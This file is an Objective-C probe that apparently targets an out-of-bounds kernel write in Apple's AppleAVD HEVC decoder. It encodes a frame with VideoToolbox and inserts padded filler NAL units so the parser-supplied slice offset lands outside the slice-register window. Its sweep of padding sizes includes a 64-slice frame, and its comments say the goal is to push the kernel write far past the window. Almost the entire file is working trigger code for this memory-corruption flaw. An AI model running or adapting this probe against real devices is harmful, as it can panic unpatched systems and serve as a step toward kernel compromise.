#import <Foundation/Foundation.h>
#import <VideoToolbox/VideoToolbox.h>
#import <CoreVideo/CoreVideo.h>
#import <CoreMedia/CoreMedia.h>
#import <dispatch/dispatch.h>
#import "ProbeLog.h"
#import "Probes.h"

// AppleAVD HEVC decode probe.
//
// Target: 27.0.1 AppleAVD patchSliceDataSize() uses the per-slice byte offset
// (context+0x20 array) directly as a context-relative pointer and does a 32-bit
// RMW at ctx+off+0x18. 27.3 adds a range check:
//   0x342ec <= firstOffset && firstOffset + count*0x2c <= 0x602ec
// i.e. the parser-supplied slice offset must stay inside the 0x2c000-byte
// slice-register window. A stream whose first VCL slice sits past that window
// makes the kernel write outside the window.
//
// This probe encodes one HEVC frame with VideoToolbox, then rebuilds the
// sample with a filler NAL inserted before the first VCL NAL. That shifts the
// parser-visible slice byte offset by padLen. Cases sweep padLen across and
// beyond 0x2c000. Every case is logged before decode so a panic identifies it.

static dispatch_semaphore_t gEncSem = NULL;
static CMSampleBufferRef gEncSB = NULL;

static dispatch_semaphore_t gDecSem = NULL;
static int gDecCount = 0;

static void AVDEncCallback(void *refcon, void *sf, OSStatus status,
                           VTEncodeInfoFlags flags, CMSampleBufferRef sb) {
    if (sb) gEncSB = (CMSampleBufferRef)CFRetain(sb);
    [[ProbeLog shared] log:@"AVD enc cb status=%d flags=%u sb=%p", (int)status,
        (unsigned)flags, sb];
    if (gEncSem) dispatch_semaphore_signal(gEncSem);
}

static void AVDDecCallback(void *refcon, void *sf, OSStatus status,
                           VTDecodeInfoFlags flags, CVImageBufferRef image,
                           CMTime pts, CMTime dur) {
    size_t w = 0, h = 0;
    if (image) {
        w = CVPixelBufferGetWidth(image);
        h = CVPixelBufferGetHeight(image);
    }
    gDecCount++;
    [[ProbeLog shared] log:@"AVD dec cb status=%d flags=%u image=%p %zux%zu",
        (int)status, (unsigned)flags, image, w, h];
    if (gDecSem) dispatch_semaphore_signal(gDecSem);
}

// Encode one HEVC frame. Returns a +1 sample buffer or NULL.
static CMSampleBufferRef AVDEncodeHEVC(int w, int h, int q, int slices) {
    VTCompressionSessionRef enc = NULL;
    OSStatus st = VTCompressionSessionCreate(kCFAllocatorDefault, w, h,
        kCMVideoCodecType_HEVC, NULL, NULL, NULL, AVDEncCallback, NULL, &enc);
    [[ProbeLog shared] log:@"AVD enc: create %dx%d q=%d slices=%d st=%d enc=%p",
        w, h, q, slices, (int)st, enc];
    if (st != noErr || !enc) return NULL;

    NSDictionary *props = @{
        (__bridge NSString *)kVTCompressionPropertyKey_RealTime: @NO,
        (__bridge NSString *)kVTCompressionPropertyKey_AllowFrameReordering: @NO,
        (__bridge NSString *)kVTCompressionPropertyKey_ProfileLevel:
            (__bridge NSString *)kVTProfileLevel_HEVC_Main_AutoLevel,
    };
    VTSessionSetProperties((VTSessionRef)enc, (__bridge CFDictionaryRef)props);
    if (q > 0) {
        VTSessionSetProperty((VTSessionRef)enc,
            kVTCompressionPropertyKey_Quality, (__bridge CFNumberRef)@(q));
    }
    if (slices > 0) {
        // Private AVE property used by the existing encode matrix; the decoder
        // command then carries this many slice entries.
        OSStatus ps = VTSessionSetProperty((VTSessionRef)enc,
            CFSTR("NumberOfSlices"), (__bridge CFNumberRef)@(slices));
        [[ProbeLog shared] log:@"AVD enc: NumberOfSlices=%d st=%d", slices, (int)ps];
    }

    CVPixelBufferRef pb = NULL;
    NSDictionary *attrs = @{ (__bridge NSString *)kCVPixelBufferIOSurfacePropertiesKey: @{} };
    CVReturn cv = CVPixelBufferCreate(kCFAllocatorDefault, w, h,
        kCVPixelFormatType_32BGRA, (__bridge CFDictionaryRef)attrs, &pb);
    if (cv != kCVReturnSuccess || !pb) {
        [[ProbeLog shared] log:@"AVD enc: pixel buffer failed cv=%d", (int)cv];
        VTCompressionSessionInvalidate(enc);
        CFRelease(enc);
        return NULL;
    }
    CVPixelBufferLockBaseAddress(pb, 0);
    uint8_t *base = CVPixelBufferGetBaseAddress(pb);
    size_t bpr = CVPixelBufferGetBytesPerRow(pb);
    for (int y = 0; y < h; y++) {
        uint8_t *row = base + (size_t)y * bpr;
        for (int x = 0; x < w; x++) {
            row[x * 4 + 0] = (uint8_t)(x * 7 + y * 3);
            row[x * 4 + 1] = (uint8_t)(x * 3 + y * 5);
            row[x * 4 + 2] = (uint8_t)(x + y);
            row[x * 4 + 3] = 0xff;
        }
    }
    CVPixelBufferUnlockBaseAddress(pb, 0);

    gEncSem = dispatch_semaphore_create(0);
    gEncSB = NULL;
    VTEncodeInfoFlags eflags = 0;
    st = VTCompressionSessionEncodeFrame(enc, pb, CMTimeMake(0, 30), CMTimeMake(1, 30),
        NULL, NULL, &eflags);
    [[ProbeLog shared] log:@"AVD enc: encode st=%d flags=%u", (int)st, (unsigned)eflags];
    if (st == noErr) {
        dispatch_semaphore_wait(gEncSem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC));
    }
    VTCompressionSessionCompleteFrames(enc, kCMTimeInvalid);
    CVPixelBufferRelease(pb);
    VTCompressionSessionInvalidate(enc);
    CFRelease(enc);

    CMSampleBufferRef out = gEncSB;
    gEncSB = NULL;
    gEncSem = NULL;
    return out;
}

static NSData *AVDSampleData(CMSampleBufferRef sb) {
    CMBlockBufferRef bb = CMSampleBufferGetDataBuffer(sb);
    if (!bb) return nil;
    size_t len = CMBlockBufferGetDataLength(bb);
    NSMutableData *d = [NSMutableData dataWithLength:len];
    if (CMBlockBufferCopyDataBytes(bb, 0, len, d.mutableBytes) != kCMBlockBufferNoErr) return nil;
    return d;
}

// Split a length-prefixed (4-byte BE) or Annex-B HEVC sample into NAL units.
// Each returned NSData is one NAL including its 2-byte HEVC header.
static NSArray<NSData *> *AVDSplitNALs(NSData *d, BOOL *annexBOut) {
    NSMutableArray *out = [NSMutableArray array];
    const uint8_t *p = d.bytes;
    NSUInteger n = d.length;
    if (n < 4) return out;

    BOOL annexB = NO;
    NSUInteger scLen = 0;
    if (n >= 5 && p[0] == 0 && p[1] == 0 && p[2] == 0 && p[3] == 1) {
        annexB = YES; scLen = 4;
    } else if (n >= 4 && p[0] == 0 && p[1] == 0 && p[2] == 1) {
        annexB = YES; scLen = 3;
    }

    if (!annexB) {
        NSUInteger off = 0;
        while (off + 4 <= n) {
            uint32_t l = ((uint32_t)p[off] << 24) | ((uint32_t)p[off+1] << 16) |
                         ((uint32_t)p[off+2] << 8) | p[off+3];
            off += 4;
            if (l == 0 || off + l > n) break;
            [out addObject:[NSData dataWithBytes:p + off length:l]];
            off += l;
        }
    } else {
        NSUInteger off = scLen;
        NSUInteger start = off;
        while (off + 3 <= n) {
            if (p[off] == 0 && p[off+1] == 0 && p[off+2] == 1) {
                if (off > start) {
                    [out addObject:[NSData dataWithBytes:p + start length:off - start]];
                }
                off += 3;
                start = off;
            } else {
                off++;
            }
        }
        if (n > start) [out addObject:[NSData dataWithBytes:p + start length:n - start]];
    }
    if (annexBOut) *annexBOut = annexB;
    return out;
}

static NSData *AVDJoinNALs(NSArray<NSData *> *nals, BOOL annexB) {
    NSMutableData *out = [NSMutableData data];
    for (NSData *nal in nals) {
        if (annexB) {
            const uint8_t sc[3] = {0, 0, 1};
            [out appendBytes:sc length:3];
        } else {
            uint32_t l = (uint32_t)nal.length;
            uint8_t be[4] = { (uint8_t)(l >> 24), (uint8_t)(l >> 16),
                              (uint8_t)(l >> 8), (uint8_t)l };
            [out appendBytes:be length:4];
        }
        [out appendData:nal];
    }
    return out;
}

static int AVDNALType(NSData *nal) {
    if (nal.length < 2) return -1;
    const uint8_t *p = nal.bytes;
    return (p[0] >> 1) & 0x3f;
}

static CMSampleBufferRef AVDSampleWithData(NSData *data, CMVideoFormatDescriptionRef fmt,
                                           CMTime pts) {
    CMBlockBufferRef bb = NULL;
    OSStatus st = CMBlockBufferCreateWithMemoryBlock(kCFAllocatorDefault, NULL, data.length,
        kCFAllocatorDefault, NULL, 0, data.length, 0, &bb);
    if (st != noErr || !bb) return NULL;
    st = CMBlockBufferReplaceDataBytes(data.bytes, bb, 0, data.length);
    if (st != noErr) { CFRelease(bb); return NULL; }

    CMSampleTimingInfo timing = { CMTimeMake(1, 30), pts, kCMTimeInvalid };
    CMSampleBufferRef sb = NULL;
    st = CMSampleBufferCreate(kCFAllocatorDefault, bb, true, NULL, NULL, fmt,
        1, 1, &timing, 0, NULL, &sb);
    CFRelease(bb);
    if (st != noErr) return NULL;
    return sb;
}

static BOOL AVDDecodeOne(CMSampleBufferRef sb, CMVideoFormatDescriptionRef fmt,
                         const char *label) {
    NSDictionary *spec = @{
        (__bridge NSString *)kVTVideoDecoderSpecification_EnableHardwareAcceleratedVideoDecoder: @YES,
        (__bridge NSString *)kVTVideoDecoderSpecification_RequireHardwareAcceleratedVideoDecoder: @YES,
    };
    VTDecompressionSessionRef dec = NULL;
    VTDecompressionOutputCallbackRecord rec = { AVDDecCallback, NULL };
    OSStatus st = VTDecompressionSessionCreate(kCFAllocatorDefault, fmt,
        (__bridge CFDictionaryRef)spec, NULL, &rec, &dec);
    if (st != noErr || !dec) {
        [[ProbeLog shared] log:@"AVD %s: hw session create st=%d dec=%p", label, (int)st, dec];
        st = VTDecompressionSessionCreate(kCFAllocatorDefault, fmt, NULL, NULL, &rec, &dec);
        [[ProbeLog shared] log:@"AVD %s: sw session create st=%d dec=%p", label, (int)st, dec];
    } else {
        [[ProbeLog shared] log:@"AVD %s: hw session create ok dec=%p", label, dec];
    }
    if (st != noErr || !dec) return NO;

    gDecSem = dispatch_semaphore_create(0);
    gDecCount = 0;
    VTDecodeInfoFlags iflags = 0;
    st = VTDecompressionSessionDecodeFrame(dec, sb, 0, NULL, &iflags);
    [[ProbeLog shared] log:@"AVD %s: decode st=%d iflags=%u", label, (int)st, (unsigned)iflags];
    if (st == noErr) {
        dispatch_semaphore_wait(gDecSem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
        VTDecompressionSessionWaitForAsynchronousFrames(dec);
    }
    gDecSem = NULL;
    VTDecompressionSessionInvalidate(dec);
    CFRelease(dec);
    return st == noErr;
}

// Insert a filler NAL (HEVC FD_NUT, type 38) of padLen bytes before the first
// VCL NAL. Returns nil if no VCL NAL is present.
static NSData *AVDInsertFiller(NSData *sample, NSUInteger padLen, BOOL *annexBOut) {
    BOOL annexB = NO;
    NSArray<NSData *> *nals = AVDSplitNALs(sample, &annexB);
    NSMutableArray *out = [NSMutableArray arrayWithCapacity:nals.count + 1];
    BOOL inserted = NO;
    for (NSData *nal in nals) {
        int t = AVDNALType(nal);
        if (!inserted && t >= 0 && t <= 31) {
            NSMutableData *f = [NSMutableData dataWithCapacity:padLen + 2];
            const uint8_t hdr[2] = { (uint8_t)(38 << 1), 0x01 };
            [f appendBytes:hdr length:2];
            if (padLen) {
                NSMutableData *payload = [NSMutableData dataWithLength:padLen];
                memset(payload.mutableBytes, 0xFF, padLen);
                [f appendData:payload];
            }
            [out addObject:f];
            inserted = YES;
        }
        [out addObject:nal];
    }
    if (!inserted) return nil;
    if (annexBOut) *annexBOut = annexB;
    return AVDJoinNALs(out, annexB);
}

void ProbeAVD_Decode(void) {
    [[ProbeLog shared] log:@"AVD: HEVC decode reachability + slice-offset sweep"];

    CMSampleBufferRef enc = AVDEncodeHEVC(640, 480, 0, 0);
    if (!enc) {
        [[ProbeLog shared] log:@"AVD: encode failed, abort"];
        return;
    }
    CMVideoFormatDescriptionRef fmt =
        (CMVideoFormatDescriptionRef)CFRetain(CMSampleBufferGetFormatDescription(enc));
    NSData *sample = AVDSampleData(enc);
    CFRelease(enc);
    if (!fmt || !sample) {
        [[ProbeLog shared] log:@"AVD: no format/sample fmt=%p len=%lu", fmt,
            (unsigned long)sample.length];
        if (fmt) CFRelease(fmt);
        return;
    }

    BOOL annexB = NO;
    NSArray<NSData *> *nals = AVDSplitNALs(sample, &annexB);
    [[ProbeLog shared] log:@"AVD: sample len=%lu annexB=%d nals=%lu",
        (unsigned long)sample.length, (int)annexB, (unsigned long)nals.count];
    for (NSUInteger i = 0; i < nals.count; i++) {
        NSData *nal = nals[i];
        [[ProbeLog shared] log:@"AVD: nal[%lu] type=%d len=%lu",
            (unsigned long)i, AVDNALType(nal), (unsigned long)nal.length];
    }

    // Baseline: decode the untouched sample.
    CMSampleBufferRef base = AVDSampleWithData(sample, fmt, CMTimeMake(0, 30));
    if (base) {
        AVDDecodeOne(base, fmt, "baseline");
        CFRelease(base);
    } else {
        [[ProbeLog shared] log:@"AVD baseline: sample buffer create failed"];
    }

    // Padded cases: first VCL NAL byte offset grows past the 0x2c000 window.
    const NSUInteger pads[] = { 0x1000, 0x8000, 0x2c000, 0x30000, 0x40000, 0x100000 };
    for (size_t i = 0; i < sizeof(pads) / sizeof(pads[0]); i++) {
        BOOL ab = NO;
        NSData *mod = AVDInsertFiller(sample, pads[i], &ab);
        if (!mod) {
            [[ProbeLog shared] log:@"AVD pad[%zu]=0x%lx: no VCL nal, skip",
                i, (unsigned long)pads[i]];
            continue;
        }
        [[ProbeLog shared] log:@"AVD pad[%zu]=0x%lx: len=%lu annexB=%d",
            i, (unsigned long)pads[i], (unsigned long)mod.length, (int)ab];
        CMSampleBufferRef sb = AVDSampleWithData(mod, fmt, CMTimeMake(0, 30));
        if (!sb) {
            [[ProbeLog shared] log:@"AVD pad[%zu]: sample buffer create failed", i];
            continue;
        }
        AVDDecodeOne(sb, fmt, "pad");
        CFRelease(sb);
    }

    // Multi-slice phase: a large frame encoded with many slices, so the
    // kernel loop count at ctx+0x1c is large. Combined with a padded first
    // slice offset this walks the ctx+off+idx*0x2c write far past the window.
    CMSampleBufferRef enc2 = AVDEncodeHEVC(1920, 1080, 0, 64);
    if (enc2) {
        CMVideoFormatDescriptionRef fmt2 =
            (CMVideoFormatDescriptionRef)CFRetain(CMSampleBufferGetFormatDescription(enc2));
        NSData *sample2 = AVDSampleData(enc2);
        CFRelease(enc2);
        if (fmt2 && sample2) {
            BOOL ab2 = NO;
            NSArray<NSData *> *nals2 = AVDSplitNALs(sample2, &ab2);
            [[ProbeLog shared] log:@"AVD slice: len=%lu annexB=%d nals=%lu",
                (unsigned long)sample2.length, (int)ab2, (unsigned long)nals2.count];
            CMSampleBufferRef sb2 = AVDSampleWithData(sample2, fmt2, CMTimeMake(0, 30));
            if (sb2) { AVDDecodeOne(sb2, fmt2, "slice-base"); CFRelease(sb2); }
            const NSUInteger pads2[] = { 0x30000, 0x40000 };
            for (size_t i = 0; i < sizeof(pads2) / sizeof(pads2[0]); i++) {
                BOOL ab = NO;
                NSData *mod = AVDInsertFiller(sample2, pads2[i], &ab);
                if (!mod) {
                    [[ProbeLog shared] log:@"AVD slice pad[%zu]: insert failed", i];
                    continue;
                }
                [[ProbeLog shared] log:@"AVD slice pad[%zu]=0x%lx: len=%lu",
                    i, (unsigned long)pads2[i], (unsigned long)mod.length];
                CMSampleBufferRef sb = AVDSampleWithData(mod, fmt2, CMTimeMake(0, 30));
                if (sb) { AVDDecodeOne(sb, fmt2, "slice-pad"); CFRelease(sb); }
            }
        }
        if (fmt2) CFRelease(fmt2);
    } else {
        [[ProbeLog shared] log:@"AVD slice: multi-slice encode failed"];
    }

    CFRelease(fmt);
    [[ProbeLog shared] log:@"AVD: sweep done decCallbacks=%d", gDecCount];
}
